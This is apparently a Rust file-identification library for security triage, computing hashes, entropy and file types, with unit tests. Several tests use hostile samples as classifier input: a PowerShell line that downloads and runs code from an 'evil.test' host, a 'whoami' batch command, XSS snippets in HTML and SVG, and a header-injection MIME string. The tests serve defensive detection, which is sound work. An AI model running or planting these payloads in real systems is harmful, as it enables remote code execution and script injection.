pub mod digests;
pub mod magic;
mod models;
mod mp3;
pub mod pickle;
pub mod ssdeep;
pub mod text;

use std::path::Path;

use serde::{Deserialize, Serialize};
use thiserror::Error;

pub use digests::{
    compute_digests, compute_entropy, compute_entropy_profile, dotdump_preview, FileDigests,
};
pub use magic::identify_media;
pub use magic::{
    identify_binary, identify_closed_container, open_zip_validated, validate_zip_bytes, TypeMatch,
    MAX_ZIP64_EXTENSIBLE_DATA_SIZE, MAX_ZIP_CENTRAL_DIRECTORY_SIZE,
};
pub use models::{identify_model, identify_model_archive};
pub use mp3::{mp3_frame, Mp3Frame};
pub use ssdeep::compute_ssdeep;
pub use text::{identify_text, is_likely_text};

/// Errors produced during file identification.
#[derive(Debug, Error)]
pub enum IdentifyError {
    #[error("I/O error reading file: {0}")]
    Io(#[from] std::io::Error),
}

/// Complete single-pass identification result for a file or byte buffer.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct IdentifyResult {
    pub sha256: String,
    pub sha1: String,
    pub md5: String,
    pub ssdeep: String,
    pub entropy: f64,
    pub entropy_profile: Vec<f64>,
    pub size: u64,
    pub ascii: String,
    pub hex: String,
    pub file_type: String,
    pub mime: String,
    pub magic: String,
}

/// Identify raw bytes and compute all hashes, fuzzy hash, entropy, previews, type, MIME, and magic.
pub fn identify_bytes(data: &[u8]) -> IdentifyResult {
    identify_bytes_with_name(data, None)
}

/// Identify raw bytes with an optional filename hint for ambiguous script tiebreaking.
pub fn identify_bytes_with_name(data: &[u8], filename: Option<&str>) -> IdentifyResult {
    let digests = compute_digests(data);
    let mut type_match = identify_binary(data).unwrap_or_else(|| identify_text(data, filename));
    // Language models come with templates, which look like the text that they make.
    let is_template = filename.is_some_and(|name| name.to_ascii_lowercase().ends_with(".jinja"))
        && matches!(
            type_match.file_type.split('/').next(),
            Some("text" | "code")
        );
    if is_template {
        type_match = TypeMatch::new("code/jinja", "text/plain", "Jinja template");
    }
    if type_match.file_type == "unknown" {
        if let Some(found) = magic::identify_after_other_bytes(data) {
            type_match = found;
        }
    }

    IdentifyResult {
        sha256: digests.sha256,
        sha1: digests.sha1,
        md5: digests.md5,
        ssdeep: digests.ssdeep,
        entropy: digests.entropy,
        entropy_profile: digests.entropy_profile,
        size: digests.size,
        ascii: digests.ascii,
        hex: digests.hex,
        file_type: type_match.file_type,
        mime: type_match.mime,
        magic: type_match.magic,
    }
}

/// Read a file from disk and run full identification.
pub fn identify_file(path: impl AsRef<Path>) -> Result<IdentifyResult, IdentifyError> {
    let path_ref = path.as_ref();
    let data = std::fs::read(path_ref)?;
    let fname = path_ref.file_name().and_then(|s| s.to_str());
    Ok(identify_bytes_with_name(&data, fname))
}

#[cfg(test)]
mod tests {
    use std::io::{Cursor, Write};

    use zip::write::SimpleFileOptions;
    use zip::ZipWriter;

    use super::*;

    fn make_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut buf = Cursor::new(Vec::new());
        {
            let mut zw = ZipWriter::new(&mut buf);
            let opts = SimpleFileOptions::default();
            for (name, content) in entries {
                zw.start_file(*name, opts).unwrap();
                zw.write_all(content).unwrap();
            }
            zw.finish().unwrap();
        }
        buf.into_inner()
    }

    fn make_minimal_pe(is_64: bool, is_dll: bool) -> Vec<u8> {
        let mut buf = vec![0u8; 256];
        buf[0] = b'M';
        buf[1] = b'Z';
        // e_lfanew = 0x80
        buf[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        buf[0x80..0x84].copy_from_slice(b"PE\0\0");
        let machine: u16 = if is_64 { 0x8664 } else { 0x014C };
        buf[0x84..0x86].copy_from_slice(&machine.to_le_bytes());
        // SizeOfOptionalHeader at pe_off + 20 (0x94)
        let opt_size: u16 = if is_64 { 112 } else { 96 };
        buf[0x94..0x96].copy_from_slice(&opt_size.to_le_bytes());
        let chars: u16 = if is_dll { 0x2002 } else { 0x0002 };
        buf[0x96..0x98].copy_from_slice(&chars.to_le_bytes());
        let opt_magic: u16 = if is_64 { 0x020B } else { 0x010B };
        buf[0x98..0x9A].copy_from_slice(&opt_magic.to_le_bytes());
        buf
    }

    fn make_minimal_elf(is_64: bool) -> Vec<u8> {
        let mut buf = vec![0u8; 64];
        buf[0..4].copy_from_slice(b"\x7FELF");
        buf[4] = if is_64 { 2 } else { 1 }; // ELFCLASS64 / ELFCLASS32
        buf[5] = 1; // ELFDATA2LSB
        buf[6] = 1; // EV_CURRENT
        buf[16..18].copy_from_slice(&2u16.to_le_bytes()); // ET_EXEC
        buf
    }

    #[test]
    fn identifies_empty_file_and_digests() {
        let r = identify_bytes(b"");
        assert_eq!(r.file_type, "empty");
        assert_eq!(r.size, 0);
        assert_eq!(r.entropy, 0.0);
        assert_eq!(
            r.sha256,
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        );
        assert_eq!(r.md5, "d41d8cd98f00b204e9800998ecf8427e");
        assert_eq!(r.sha1, "da39a3ee5e6b4b0d3255bfef95601890afd80709");
        assert_eq!(r.ssdeep, "3::");
    }

    #[test]
    fn identifies_pe_elf_macho_executables() {
        assert_eq!(
            identify_bytes(&make_minimal_pe(false, false)).file_type,
            "executable/windows/pe32"
        );
        assert_eq!(
            identify_bytes(&make_minimal_pe(true, false)).file_type,
            "executable/windows/pe64"
        );
        assert_eq!(
            identify_bytes(&make_minimal_pe(false, true)).file_type,
            "executable/windows/dll32"
        );
        assert_eq!(
            identify_bytes(&make_minimal_pe(true, true)).file_type,
            "executable/windows/dll64"
        );

        assert_eq!(
            identify_bytes(&make_minimal_elf(false)).file_type,
            "executable/linux/elf32"
        );
        assert_eq!(
            identify_bytes(&make_minimal_elf(true)).file_type,
            "executable/linux/elf64"
        );

        let mut macho = vec![0u8; 64];
        macho[0..4].copy_from_slice(&[0xCF, 0xFA, 0xED, 0xFE]);
        assert_eq!(identify_bytes(&macho).file_type, "executable/mach-o");
    }

    #[test]
    fn identifies_documents_and_zip_containers() {
        let pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n%%EOF";
        let r_pdf = identify_bytes(pdf);
        assert_eq!(r_pdf.file_type, "document/pdf");
        assert_eq!(r_pdf.mime, "application/pdf");

        let zip = make_zip(&[("readme.txt", b"hello world")]);
        assert_eq!(identify_bytes(&zip).file_type, "archive/zip");

        let docx = make_zip(&[
            ("[Content_Types].xml", b"<Types/>"),
            ("word/document.xml", b"<w:document/>"),
        ]);
        assert_eq!(identify_bytes(&docx).file_type, "document/office/word");

        let xlsx = make_zip(&[
            ("[Content_Types].xml", b"<Types/>"),
            ("xl/workbook.xml", b"<workbook/>"),
        ]);
        assert_eq!(identify_bytes(&xlsx).file_type, "document/office/excel");

        let pptx = make_zip(&[
            ("[Content_Types].xml", b"<Types/>"),
            ("ppt/presentation.xml", b"<p:presentation/>"),
        ]);
        assert_eq!(
            identify_bytes(&pptx).file_type,
            "document/office/powerpoint"
        );

        let apk = make_zip(&[
            ("AndroidManifest.xml", b"binaryxml"),
            ("classes.dex", b"dex"),
        ]);
        assert_eq!(identify_bytes(&apk).file_type, "archive/apk");

        let jar = make_zip(&[("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0\n")]);
        assert_eq!(identify_bytes(&jar).file_type, "archive/jar");

        let mut ole = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
        ole.extend_from_slice(&[0u8; 64]);
        assert_eq!(identify_bytes(&ole).file_type, "document/office/ole");

        let rtf = b"{\\rtf1\\ansi Hello World}";
        assert_eq!(identify_bytes(rtf).file_type, "document/office/rtf");
    }

    #[test]
    fn an_email_is_an_email_whatever_is_in_it() {
        let page = "\n\n<html><body onload=\"a()\"><script>x</script></body></html>";
        for headers in [
            "From: a@example.org\nTo: b@example.org\nSubject: Hello",
            "Received: from a (b [192.0.2.1])\n\tby c; Mon, 1 Jan 2026\nDate: today",
            "MIME-Version: 1.0\nContent-Type: text/html",
            "DKIM-Signature: v=1;\n\tb=abc\n h=from\nFrom: a@example.org\nTo: b@example.org",
            "X-Mailer: a\nX-Protective-Marking: VER=2018.4\nSubject: a",
            "From MAILER-DAEMON Mon Jan  1 00:00:00 2026\nMessage-ID: <1@a>\nDate: today",
        ] {
            for line_end in ["\n", "\r\n"] {
                let mail = format!("{headers}{page}").replace('\n', line_end);
                let found = |name| identify_bytes_with_name(mail.as_bytes(), Some(name)).file_type;
                assert_eq!(found("a.eml"), "document/email", "{headers}");
                assert_eq!(found("message"), "document/email", "{headers}");
                // A browser opens this one, and shows the page.
                assert_eq!(found("a.html"), "code/html", "{headers}");
            }
        }
        for other in [
            "HTTP/1.1 200 OK\nDate: today\nContent-Type: text/html\n\n<html></html>",
            "Date: today\nContent-Type: text/html\n\n<html></html>",
            "From: a@example.org\n<html><body>",
            "Notes from: me\nTo: you\n<body >",
        ] {
            assert_eq!(
                identify_bytes(other.as_bytes()).file_type,
                "code/html",
                "{other}"
            );
        }
    }

    #[test]
    fn large_json_is_json_even_with_markup_in_it() {
        let entry = r#"{"text":"<div onclick=\"a()\"><script>x</script></div>"},"#;
        let json = format!("[{}0]", entry.repeat(30_000));
        assert!(json.len() > 1024 * 1024);
        assert_eq!(identify_bytes(json.as_bytes()).file_type, "code/json");
    }

    #[test]
    fn names_media_and_containers_that_cannot_be_opened() {
        let at = |offset: usize, magic: &[u8]| {
            let mut data = vec![0u8; offset + 64];
            data[offset..offset + magic.len()].copy_from_slice(magic);
            data
        };
        let mut disk = vec![1u8; 2048];
        disk[1536..1540].copy_from_slice(b"koly");
        for (data, expected) in [
            (at(0, b"wOF2\0\x01\0\0"), "font/woff2"),
            (at(0, b"\0\x01\0\0\0\x0E\0\x80\0\x03\0\x60GSUB"), "font/ttf"),
            (at(0, b"RIFF\x10\0\0\0WAVEfmt "), "audio/wav"),
            (at(0, b"\0\0\0\x20ftypisom"), "video/mp4"),
            (at(0, b"\0\0\0\x20ftypheic"), "image/heif"),
            (at(32769, b"CD001"), "archive/iso"),
            (at(0, b"!<arch>\ndebian-binary   "), "archive/ar"),
            (
                at(0, b"\xE4\x52\x5C\x7B\x8C\xD8\xA7\x4D"),
                "document/onenote",
            ),
            (at(4, b"Standard Jet DB"), "document/access"),
            (at(0, b"\0\x01\0\0Standard ACE DB"), "document/access"),
            (disk, "archive/dmg"),
        ] {
            assert_eq!(identify_bytes(&data).file_type, expected);
        }
        // Text can start in the same way.
        for text in [
            "ID3 tags hold the name of a song.",
            "070701,Sydney,12",
            "true if it is on",
            "LZIP is a program",
            "-----BEGIN PGP MESSAGE-----\n\nhQ==\n",
        ] {
            assert_eq!(
                identify_bytes(text.as_bytes()).file_type,
                "text/plain",
                "{text}"
            );
        }
    }

    #[test]
    fn identifies_archives_images_and_pcap() {
        let gz = [0x1F, 0x8B, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00];
        assert_eq!(identify_bytes(&gz).file_type, "archive/gzip");

        let sz = [0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C, 0x00, 0x04];
        assert_eq!(identify_bytes(&sz).file_type, "archive/7-zip");

        let rar = b"Rar!\x1A\x07\x01\x00\x00";
        assert_eq!(identify_bytes(rar).file_type, "archive/rar");

        let mut tar = vec![0u8; 512];
        tar[0..8].copy_from_slice(b"test.txt");
        tar[257..262].copy_from_slice(b"ustar");
        tar[262] = 0;
        tar[148..156].fill(b' ');
        let chk: u32 = tar[..512].iter().map(|&b| u32::from(b)).sum();
        let chk_str = format!("{chk:06o}\0 ");
        tar[148..156].copy_from_slice(chk_str.as_bytes());
        assert_eq!(identify_bytes(&tar).file_type, "archive/tar");

        let png = [0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00];
        assert_eq!(identify_bytes(&png).file_type, "image/png");

        let jpg = [0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
        assert_eq!(identify_bytes(&jpg).file_type, "image/jpeg");

        let gif = b"GIF89a\x01\x00\x01\x00";
        assert_eq!(identify_bytes(gif).file_type, "image/gif");

        let pcap = [0xD4, 0xC3, 0xB2, 0xA1, 0x02, 0x00, 0x04, 0x00];
        assert_eq!(identify_bytes(&pcap).file_type, "network/pcap");
    }

    #[test]
    fn identifies_scripts_markup_and_structured_text() {
        let html = b"<!DOCTYPE html><html><head><title>Test</title></head><body>Hi</body></html>";
        assert_eq!(identify_bytes(html).file_type, "code/html");

        let ps = b"$wc = New-Object System.Net.WebClient\nInvoke-Expression ($wc.DownloadString('http://evil.test/a'))";
        assert_eq!(identify_bytes(ps).file_type, "code/powershell");

        let py = b"#!/usr/bin/env python3\nimport os\ndef main():\n    print(os.getcwd())\n";
        assert_eq!(identify_bytes(py).file_type, "code/python");

        let sh = b"#!/bin/bash\nexport FOO=bar\necho $FOO\n";
        assert_eq!(identify_bytes(sh).file_type, "code/shell");

        let bat = b"@echo off\nsetlocal\ncmd.exe /c whoami\n";
        assert_eq!(identify_bytes(bat).file_type, "code/batch");

        let vbs = b"On Error Resume Next\nSet sh = CreateObject(\"WScript.Shell\")\n";
        assert_eq!(identify_bytes(vbs).file_type, "code/vbs");

        let js = b"const fetchUrl = () => { console.log('hi'); };\nmodule.exports = fetchUrl;\n";
        assert_eq!(identify_bytes(js).file_type, "code/javascript");

        let json = br#"{"status":"ok","items":[1,2,3]}"#;
        assert_eq!(identify_bytes(json).file_type, "code/json");

        let xml = b"<?xml version=\"1.0\" encoding=\"UTF-8\"?><root><item>1</item></root>";
        assert_eq!(identify_bytes(xml).file_type, "code/xml");

        let yara = b"rule DetectEvil {\n  strings:\n    $a = \"evil\"\n  condition:\n    $a\n}";
        assert_eq!(identify_bytes(yara).file_type, "code/yara");

        let c_src = b"#include <stdio.h>\nint main() { printf(\"hi\\n\"); return 0; }\n";
        assert_eq!(identify_bytes(c_src).file_type, "code/c");

        let plain = b"Just a simple plain text note with no code markers at all.";
        assert_eq!(identify_bytes(plain).file_type, "text/plain");
    }

    #[test]
    fn identifies_high_entropy_blob_and_previews() {
        // Uniform distribution of all 256 byte values repeated -> exact entropy 8.0
        let mut high = Vec::with_capacity(256 * 16);
        for _ in 0..16 {
            for b in 0u8..=255 {
                high.push(b);
            }
        }
        let r = identify_bytes(&high);
        assert_eq!(r.file_type, "unknown");
        assert!(
            (r.entropy - 8.0).abs() < 1e-9,
            "expected entropy 8.0, got {}",
            r.entropy
        );
        assert!(!r.entropy_profile.is_empty());
        assert_eq!(r.ascii.len(), 64);
        assert_eq!(r.hex.len(), 128);
        assert_eq!(r.size, 4096);
    }

    #[test]
    fn rejects_spoofed_pdf_and_tar_magic() {
        // Embedded %PDF- inside HTML comment or script must NOT be classified as PDF
        let spoofed_html = b"<!-- %PDF-1.7 --><html><script>alert(1)</script></html>";
        assert_eq!(identify_bytes(spoofed_html).file_type, "code/html");

        let spoofed_py = b"#!/usr/bin/env python3\n# %PDF-1.7\nimport os\n";
        assert_eq!(identify_bytes(spoofed_py).file_type, "code/python");

        // Leading UTF-8 BOM + ASCII whitespace before %PDF- IS valid PDF
        let bom_pdf = b"\xEF\xBB\xBF  \r\n%PDF-1.7\n%%EOF";
        assert_eq!(identify_bytes(bom_pdf).file_type, "document/pdf");

        // Spoofed 'ustar' at offset 257 inside HTML without valid TAR checksum must NOT be archive/tar
        let mut spoofed_tar_html = b"<html><body>".to_vec();
        spoofed_tar_html.resize(257, b' ');
        spoofed_tar_html.extend_from_slice(b"ustar\0");
        spoofed_tar_html.resize(512, b' ');
        spoofed_tar_html.extend_from_slice(b"<script>alert(1)</script></body></html>");
        assert_eq!(identify_bytes(&spoofed_tar_html).file_type, "code/html");

        // Spoofed 'ustar' at offset 257 inside a PNG must remain image/png
        let mut png_ustar = vec![0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A];
        png_ustar.resize(512, 0);
        png_ustar[257..262].copy_from_slice(b"ustar");
        assert_eq!(identify_bytes(&png_ustar).file_type, "image/png");
    }

    #[test]
    fn zip_validation_blocks_multi_eocd_and_malformed_zip64() {
        let valid = make_zip(&[("a.txt", b"hello")]);
        assert!(validate_zip_bytes(&valid).is_ok());
        assert!(open_zip_validated(&valid).is_ok());

        // Appending a second PK\x05\x06 EOCD signature triggers anti-backtracking rejection
        let mut multi_eocd = valid.clone();
        multi_eocd.extend_from_slice(b"PK\x05\x06");
        multi_eocd.extend_from_slice(&[0u8; 18]);
        assert!(validate_zip_bytes(&multi_eocd).is_err());
        assert!(open_zip_validated(&multi_eocd).is_err());

        // Truncated ZIP64 locator (sentinel values in EOCD without locator) is rejected
        let mut bad_z64 = vec![0u8; 22];
        bad_z64[0..4].copy_from_slice(b"PK\x05\x06");
        bad_z64[12..16].copy_from_slice(&u32::MAX.to_le_bytes());
        bad_z64[16..20].copy_from_slice(&u32::MAX.to_le_bytes());
        assert!(validate_zip_bytes(&bad_z64).is_err());

        // Oversized ZIP64 extensible data (> 64 KiB) is rejected before ZipArchive::new
        let ext_len = (MAX_ZIP64_EXTENSIBLE_DATA_SIZE as usize) + 16;
        let eocd64_size = 44u64 + (ext_len as u64);
        let mut big_ext = Vec::with_capacity(56 + ext_len + 20 + 22);
        big_ext.extend_from_slice(b"PK\x06\x06");
        big_ext.extend_from_slice(&eocd64_size.to_le_bytes());
        big_ext.extend_from_slice(&[0u8; 44]); // fixed fields (all 0)
        big_ext.extend(std::iter::repeat_n(0u8, ext_len));
        // ZIP64 EOCD locator at offset 56 + ext_len pointing to EOCD64 at offset 0
        big_ext.extend_from_slice(b"PK\x06\x07");
        big_ext.extend_from_slice(&0u32.to_le_bytes()); // disk with CD
        big_ext.extend_from_slice(&0u64.to_le_bytes()); // EOCD64 offset = 0
        big_ext.extend_from_slice(&1u32.to_le_bytes()); // total disks = 1
                                                        // ZIP32 EOCD with ZIP64 sentinels
        big_ext.extend_from_slice(b"PK\x05\x06");
        big_ext.extend_from_slice(&0u16.to_le_bytes());
        big_ext.extend_from_slice(&0u16.to_le_bytes());
        big_ext.extend_from_slice(&u16::MAX.to_le_bytes());
        big_ext.extend_from_slice(&u16::MAX.to_le_bytes());
        big_ext.extend_from_slice(&u32::MAX.to_le_bytes());
        big_ext.extend_from_slice(&u32::MAX.to_le_bytes());
        big_ext.extend_from_slice(&0u16.to_le_bytes());
        assert!(validate_zip_bytes(&big_ext).is_err());
    }

    #[test]
    fn zip_classification_normalizes_paths_handles_many_entries_and_sanitizes_odf_mime() {
        // Case-variant & './'-prefixed OOXML disguised with AndroidManifest.xml -> document/office/word
        let disguised_ooxml = make_zip(&[
            ("AndroidManifest.xml", b"decoy"),
            ("./[Content_Types].xml", b"<Types/>"),
            ("./Word/Document.xml", b"<w:document/>"),
        ]);
        assert_eq!(
            identify_bytes(&disguised_ooxml).file_type,
            "document/office/word"
        );

        // ODF mimetype takes precedence over APK/JAR markers and emits canonical MIME constant
        let odt_with_decoy = make_zip(&[
            ("mimetype", b"application/vnd.oasis.opendocument.text"),
            ("AndroidManifest.xml", b"decoy"),
            ("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0\n"),
        ]);
        let r_odt = identify_bytes(&odt_with_decoy);
        assert_eq!(r_odt.file_type, "document/odt/text");
        assert_eq!(r_odt.mime, "application/vnd.oasis.opendocument.text");

        // Spoofed/header-injection mimetype must NOT be reflected into IdentifyResult.mime
        let spoofed_mime = make_zip(&[(
            "mimetype",
            b"text/html; opendocument.text\r\nX-Injected: evil",
        )]);
        let r_spoof = identify_bytes(&spoofed_mime);
        assert_eq!(r_spoof.file_type, "archive/zip");
        assert_eq!(r_spoof.mime, "application/zip");
        assert!(!r_spoof.mime.contains('\r'));
        assert!(!r_spoof.mime.contains("text/html"));

        // OOXML markers placed after >4096 dummy entries are still detected
        let mut entries: Vec<(String, Vec<u8>)> = (0..4105)
            .map(|i| (format!("pad/{i:05}.txt"), Vec::new()))
            .collect();
        entries.push(("[Content_Types].xml".to_string(), b"<Types/>".to_vec()));
        entries.push(("word/document.xml".to_string(), b"<w:document/>".to_vec()));
        let refs: Vec<(&str, &[u8])> = entries
            .iter()
            .map(|(k, v)| (k.as_str(), v.as_slice()))
            .collect();
        let big_docx = make_zip(&refs);
        assert_eq!(identify_bytes(&big_docx).file_type, "document/office/word");
    }

    #[test]
    fn identifies_svg_padded_html_and_utf16_payloads() {
        // SVG classification (root <svg>, with XML prolog + embedded <script>, and .svg tiebreaker)
        let svg_direct = b"<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"></svg>";
        let r_svg = identify_bytes(svg_direct);
        assert_eq!(r_svg.file_type, "image/svg");
        assert_eq!(r_svg.mime, "image/svg+xml");

        let svg_xml = b"<?xml version=\"1.0\"?><svg><script>alert(1)</script></svg>";
        assert_eq!(identify_bytes(svg_xml).file_type, "image/svg");

        let svg_hint = identify_bytes_with_name(b"plain", Some("diagram.svg"));
        assert_eq!(svg_hint.file_type, "image/svg");
        assert_eq!(svg_hint.mime, "image/svg+xml");

        // HTML padded beyond 64 KiB with whitespace or comments is still classified as code/html
        let mut padded_html = vec![b' '; 70_000];
        padded_html.extend_from_slice(b"<html><body><script>alert(1)</script></body></html>");
        assert_eq!(identify_bytes(&padded_html).file_type, "code/html");

        let mut comment_padded = b"<!-- ".to_vec();
        comment_padded.extend(std::iter::repeat_n(b'A', 70_000));
        comment_padded.extend_from_slice(b" --><svg onload=alert(1)></svg>");
        assert_eq!(identify_bytes(&comment_padded).file_type, "image/svg");

        // UTF-16LE with BOM: HTML, SVG, and PowerShell
        let encode_utf16le = |s: &str, bom: bool| -> Vec<u8> {
            let mut out = Vec::new();
            if bom {
                out.extend_from_slice(&[0xFF, 0xFE]);
            }
            for u in s.encode_utf16() {
                out.extend_from_slice(&u.to_le_bytes());
            }
            out
        };
        let encode_utf16be = |s: &str, bom: bool| -> Vec<u8> {
            let mut out = Vec::new();
            if bom {
                out.extend_from_slice(&[0xFE, 0xFF]);
            }
            for u in s.encode_utf16() {
                out.extend_from_slice(&u.to_be_bytes());
            }
            out
        };

        let u16_svg = encode_utf16le("<svg onload=\"alert(1)\"></svg>", true);
        assert!(is_likely_text(&u16_svg));
        assert_eq!(identify_bytes(&u16_svg).file_type, "image/svg");

        let u16_ps = encode_utf16le(
            "$wc = New-Object System.Net.WebClient\nInvoke-Expression ($wc.DownloadString('http://evil.test'))",
            false,
        );
        assert!(is_likely_text(&u16_ps));
        assert_eq!(identify_bytes(&u16_ps).file_type, "code/powershell");

        let u16be_html =
            encode_utf16be("<html><body><script>alert(1)</script></body></html>", true);
        assert!(is_likely_text(&u16be_html));
        assert_eq!(identify_bytes(&u16be_html).file_type, "code/html");
    }
}
